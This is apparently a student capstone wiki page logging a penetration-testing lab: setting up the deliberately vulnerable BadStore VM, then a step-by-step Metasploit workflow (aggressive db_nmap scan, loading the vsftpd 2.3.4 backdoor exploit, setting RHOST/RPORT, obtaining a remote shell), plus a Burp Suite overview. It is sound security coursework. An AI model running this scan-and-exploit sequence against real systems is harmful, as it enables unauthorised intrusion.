# Project 2 Milestones
* [Network Chart](https://github.com/bgates17/CCC-410-Capstone/wiki/Network)
* [Overview Video](https://youtu.be/KueylfTTbeE)
## Setting Up VM
* I found an exploitable web server ISO file called BadStore.net
* I downloaded the ISO and put it on my network in VMware
* I went to the IP on my kali box and the webserver is up and running
* Link to ISO is [here](https://www.vulnhub.com/entry/badstore-123,41/)

## Researching Metasploit
https://www.exploit-db.com/docs/english/44040-the-easiest-metasploit-guide-you%E2%80%99ll-ever-read.pdf
### Starting the framework
* Either click on Metasploit Framework or type "msfconsole"
### Scanning
* db_nmap -v -T4 -PA -sV --version-all --osscan-guess -A -sS -p 1-65535 <IP address of target>
### Checking the services
* services
### Research
* Look at one of the open ports and look at what is running on it (under info)
* For example: vsftpd 2.3.4 is running on port 21
### Find an exploit
* search (name of running service)
* For example: search vsftpd
### Use the exploit
* use (path of exploit)
* For example: use exploit/unix/ftp/vsftpd_234_backdoor
### Configure the exploit
* Type "info" to see all the variables
* Type "set RHOST <IP>" to set the host to the correct VM
* Type "set RPORT <port>" to set the correct port to attack
### Run the exploit
* Type "run"
* You should now be in the command line of the target VM
### Test
* Type "whoami" and "hostname" to make sure you are in the VM 
### Exit
* Type "exit" to get out of the remote shell
* Type "back" to get out of the exploit module

## Researching BurpSuite
https://portswigger.net/burp/documentation/desktop/penetration-testing
### Doing a quick scan on the dashboard tab
* Click "New Scan"
* Type in the URL you want to scan (ex. badstores URL)
* Details of the scan will be shown
### Other Feautures 
* Using the "Target" and "Site Map" tab you can see the structure of the websites and vulnerabilities within them
* The "proxy" tab can be used to intercept traffic
* Using "intruder" to create customized attacks or use automated attacks

## Demo
* [Demo Video!](https://youtu.be/v3rLKUbzBSM)

## Future Deliverables
* For a challenge and deeper look I could create another target VM called "Metasploitable 3"
* I could try using Nessus